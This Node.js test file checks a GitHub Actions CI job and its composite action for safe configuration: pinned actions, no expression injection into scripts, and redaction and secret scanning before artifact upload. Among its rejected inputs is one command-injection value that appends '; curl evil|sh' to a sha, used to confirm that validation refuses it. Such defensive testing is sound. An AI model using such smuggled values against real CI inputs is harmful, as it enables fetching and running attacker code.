// Structure tests of the seed-real CI job (.github/workflows/ci.yml) and its composite action
// (.github/actions/core-images/action.yml). They read the YAML as text (no YAML parser is a dependency of this repo) and
// pin the properties that keep a public repository's logs, artifacts and cache safe: nothing in a script is expanded from
// an expression, the mask descriptor is open before the test starts, only redacted files are uploaded, the cache key is
// exact and the pinned backend is checked after both ways of getting the images. Docs: docs/handoff/TESTING.md.
//   npm run test:scripts
"use strict";
const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");

const ROOT = path.join(__dirname, "..", "..");
const WORKFLOW = fs.readFileSync(path.join(ROOT, ".github", "workflows", "ci.yml"), "utf8");
const ACTION = fs.readFileSync(path.join(ROOT, ".github", "actions", "core-images", "action.yml"), "utf8");

// The text of a job under `jobs:` (two-space indent) up to the next job.
function jobBlock(name) {
  const lines = WORKFLOW.split("\n");
  const start = lines.findIndex((l) => l === `  ${name}:`);
  if (start === -1) return "";
  let end = lines.length;
  for (let i = start + 1; i < lines.length; i += 1) {
    if (/^ {2}[A-Za-z0-9_-]+:/.test(lines[i])) {
      end = i;
      break;
    }
  }
  return lines.slice(start, end).join("\n");
}

// Steps of a block of YAML: the text from one "- " item at the steps' indent to the next.
function stepsOf(block) {
  const lines = block.split("\n");
  const steps = [];
  let current = null;
  let indent = -1;
  for (const line of lines) {
    const m = /^(\s*)- (?:name|id|uses|run|if|shell)\b/.exec(line);
    if (m && (indent === -1 || m[1].length === indent)) {
      indent = m[1].length;
      current = [];
      steps.push(current);
    }
    if (current) current.push(line);
  }
  return steps.map((s) => s.join("\n"));
}

// The script text of every `run:` in a block (single line or block scalar).
function runScripts(block) {
  const lines = block.split("\n");
  const scripts = [];
  for (let i = 0; i < lines.length; i += 1) {
    const m = /^(\s*)(?:- )?run:\s*(.*)$/.exec(lines[i]);
    if (!m) continue;
    const keyIndent = m[1].length + (lines[i].includes("- run:") ? 2 : 0);
    if (m[2] === "|" || m[2] === ">" || m[2] === "|-") {
      const body = [];
      for (let j = i + 1; j < lines.length; j += 1) {
        const indent = /^(\s*)/.exec(lines[j])[1].length;
        if (lines[j].trim() !== "" && indent <= keyIndent) break;
        body.push(lines[j]);
      }
      scripts.push(body.join("\n"));
    } else {
      scripts.push(m[2]);
    }
  }
  return scripts;
}

const JOB = jobBlock("seed-real");

test("seed-real is a job with a timeout and a pinned runner, and takes no extra permission", () => {
  assert.notEqual(JOB, "", "ci.yml has a seed-real job");
  assert.match(JOB, /^ {4}name: seed-real$/m, "the check name is seed-real");
  assert.match(JOB, /^ {4}runs-on: ubuntu-26\.04$/m);
  assert.match(JOB, /^ {4}timeout-minutes: \d+$/m);
  assert.doesNotMatch(JOB, /^ {4}permissions:/m, "no job-level permission");
  assert.match(WORKFLOW, /^permissions:\n {2}contents: read$/m);
  assert.doesNotMatch(WORKFLOW, /\n\s+needs: .*seed-real/, "no job waits for seed-real");
});

test("the workflow runs only on pull_request, push to master and workflow_dispatch (no pull_request_target, no workflow_run)", () => {
  assert.doesNotMatch(WORKFLOW, /pull_request_target|workflow_run/);
  assert.match(WORKFLOW, /^on:\n {2}pull_request:\n {2}push:\n {4}branches: \[master\]\n {2}workflow_dispatch:\n/m);
});

test("every action the seed-real job and the image action use is pinned to a full commit sha", () => {
  const uses = [...JOB.matchAll(/^\s*(?:- )?uses: (\S+)/gm), ...ACTION.matchAll(/^\s*(?:- )?uses: (\S+)/gm)].map((m) => m[1]);
  assert.ok(uses.length >= 6, "the job and the action use several actions");
  for (const ref of uses) {
    if (ref.startsWith("./")) continue;
    assert.match(ref, /^actions\/[a-z-]+(\/[a-z-]+)?@[0-9a-f]{40}$/, `${ref}: a first-party action at a full sha`);
  }
});

test("no run script expands an expression: inputs reach scripts only through env", () => {
  const scripts = [...runScripts(JOB), ...runScripts(ACTION)];
  assert.ok(scripts.length >= 5);
  for (const script of scripts) assert.equal(script.includes("${{"), false, `an expression inside a script:\n${script}`);
  const dispatch = /^\s+core_ref:/m.test(WORKFLOW);
  assert.ok(dispatch, "workflow_dispatch has the core_ref input");
  const uses = JOB.match(/uses: \.\/\.github\/actions\/core-images\n\s+with: \{ core-ref: "\$\{\{ inputs\.core_ref \}\}" \}/);
  assert.ok(uses, "core_ref reaches the action through with:");
});

test("the mask descriptor is opened before the test starts, and the test does not go through npm", () => {
  const step = stepsOf(JOB).find((s) => s.includes("seed-real") && s.includes("tee reports/seed-real.txt"));
  assert.ok(step, "the step that runs the seed's Docker test and tees its output");
  const open = step.indexOf("exec 3>&1");
  const exported = step.indexOf("ACCOUNTS_MASK_FD=3");
  const run = step.indexOf("tee reports/seed-real.txt");
  assert.ok(open !== -1 && open < exported && exported < run, "exec 3>&1, then ACCOUNTS_MASK_FD=3, then the test");
  assert.match(step, /pipefail/, "a failing test fails the step through the pipe");
  assert.doesNotMatch(step, /npm run/, "npm drops every descriptor above 2: the masks would never reach the runner");
  assert.match(step, /scripts\['test:seed-real'\]/, "the command is the one package.json holds");
});

test("only redacted report files are uploaded, and only after redact and scan succeeded", () => {
  const steps = stepsOf(JOB);
  const upload = steps.find((s) => s.includes("upload-artifact"));
  assert.ok(upload, "a failure artifact");
  assert.match(upload, /if: \$\{\{ failure\(\) && steps\.redact\.outcome == 'success' \}\}/);
  const paths = upload.slice(upload.indexOf("path:"));
  assert.doesNotMatch(paths, /\.state|accounts|manifest/, "never the state directory");
  for (const line of paths.split("\n").slice(1)) {
    if (/^\s*(retention-days|if-no-files-found|name):/.test(line)) continue;
    if (line.trim() !== "") assert.match(line.trim(), /^reports\/[a-z-]+\.(txt|log)$/, `an upload path: ${line.trim()}`);
  }
  const redactStep = steps.find((s) => /id: redact/.test(s));
  assert.ok(redactStep, "a step with id redact");
  assert.ok(steps.indexOf(redactStep) < steps.indexOf(upload), "redact comes first");
  assert.match(redactStep, /accounts-file\.js redact /);
  assert.match(redactStep, /accounts-file\.js scan /, "the redacted files are scanned: a leftover password fails the step");
  for (const file of ["reports/seed-real.txt", "reports/backend-logs.txt", "reports/seed.log"]) {
    assert.ok(redactStep.includes(file), `${file} is redacted`);
  }
});

test("the redact step runs only when the job failed", () => {
  const redactStep = stepsOf(JOB).find((s) => /id: redact/.test(s));
  assert.ok(redactStep);
  assert.match(redactStep, /\n\s+if: failure\(\)\n/);
});

test("a successful run asserts that the raw test output holds no password", () => {
  const step = stepsOf(JOB).find((s) => /accounts-file\.js scan /.test(s) && /if: success\(\)/.test(s));
  assert.ok(step, "a scan step on success");
  assert.ok(step.includes("reports/seed-real.txt"));
});

test("the image cache key is exact: sha, compose file, OS and architecture, no restore keys", () => {
  assert.doesNotMatch(ACTION, /restore-keys/);
  const keys = [...ACTION.matchAll(/^\s+key: (.+)$/gm)].map((m) => m[1]);
  assert.equal(keys.length, 2, "restore and save use a key");
  assert.equal(keys[0], keys[1], "the same key to restore and to save");
  for (const part of ["runner.os", "runner.arch", "steps.resolve.outputs.sha", "hashFiles('ops/preview/compose.preview.yml')"]) {
    assert.ok(keys[0].includes(part), `the key has ${part}`);
  }
  assert.match(ACTION, /\[0-9a-f\]\{40\}/, "the sha is checked to be 40 lowercase hex characters");
});

test("the cache is saved only by runs that are not pull requests (a pull request restores, never saves)", () => {
  const steps = stepsOf(ACTION.slice(ACTION.indexOf("steps:")));
  const save = steps.find((s) => /actions\/cache\/save@/.test(s));
  assert.ok(save, "a save step");
  assert.match(save, /if: steps\.restore\.outputs\.cache-hit != 'true' && github\.event_name != 'pull_request'/);
});

// the resolve step's script, run on its own with the values a caller could pass
function runResolve(coreRef) {
  const { spawnSync } = require("node:child_process");
  const os = require("node:os");
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "resolve-"));
  fs.mkdirSync(path.join(dir, "ops", "ci"), { recursive: true });
  fs.mkdirSync(path.join(dir, "ops", "preview"), { recursive: true });
  fs.writeFileSync(path.join(dir, "ops", "ci", "core-ref"), "7b3bcb3050c0c8f4e2fad0df2e2176ce65c2aacf\n");
  fs.copyFileSync(path.join(ROOT, "ops", "preview", "compose.preview.yml"), path.join(dir, "ops", "preview", "compose.preview.yml"));
  const files = { out: path.join(dir, "output"), env: path.join(dir, "env"), summary: path.join(dir, "summary") };
  for (const f of Object.values(files)) fs.writeFileSync(f, "");
  const script = runScripts(ACTION)[0];
  const r = spawnSync("bash", ["-c", script], {
    cwd: dir,
    encoding: "utf8",
    env: { PATH: process.env.PATH, INPUT_CORE_REF: coreRef, GITHUB_OUTPUT: files.out, GITHUB_ENV: files.env, GITHUB_STEP_SUMMARY: files.summary, RUNNER_TEMP: dir },
  });
  return { code: r.status, out: fs.readFileSync(files.out, "utf8"), env: fs.readFileSync(files.env, "utf8"), core: fs.readFileSync(path.join(dir, "ops", "ci", "core-ref"), "utf8") };
}

test("the sha input is one line of 40 lowercase hex characters: a value with a second line is refused and writes nothing", () => {
  const sha = "0123456789abcdef0123456789abcdef01234567";
  const ok = runResolve(sha);
  assert.equal(ok.code, 0);
  assert.match(ok.out, new RegExp(`^sha=${sha}\\n`, "m"));
  assert.equal(runResolve("").code, 0, "empty: the committed pin");
  for (const bad of [`${sha}\nfoo=bar`, `x\n${sha}`, `${sha}\n; curl evil|sh`, `${sha.toUpperCase()}`, sha.slice(1), `${sha} `, `${sha}\n`]) {
    const r = runResolve(bad);
    assert.notEqual(r.code, 0, `accepted ${JSON.stringify(bad)}`);
    assert.equal(r.out, "", `${JSON.stringify(bad)}: nothing reached GITHUB_OUTPUT`);
    assert.equal(r.env, "", `${JSON.stringify(bad)}: nothing reached GITHUB_ENV`);
    assert.doesNotMatch(r.core, /foo=bar|curl/, "the pin file is not written");
  }
});

test("the backend label is compared after both the load and the build, unconditionally", () => {
  const steps = stepsOf(ACTION.slice(ACTION.indexOf("steps:")));
  const names = steps.map((s) => /name: (.+)/.exec(s)[1]);
  const load = names.findIndex((n) => /^Load the cached images/.test(n));
  const build = names.findIndex((n) => /^Build the images/.test(n));
  const check = names.findIndex((n) => /^The images carry the pinned backend/.test(n));
  const save = names.findIndex((n) => /^Keep the images/.test(n));
  assert.ok(load !== -1 && build !== -1 && check > load && check > build, "the check follows both paths");
  assert.ok(save > check, "an image with the wrong label is never saved");
  assert.doesNotMatch(steps[check], /\n\s+if:/, "the check has no condition");
  assert.match(steps[check], /org\.shoonya\.core-sha/);
  assert.match(steps[check], /exit 1/);
});
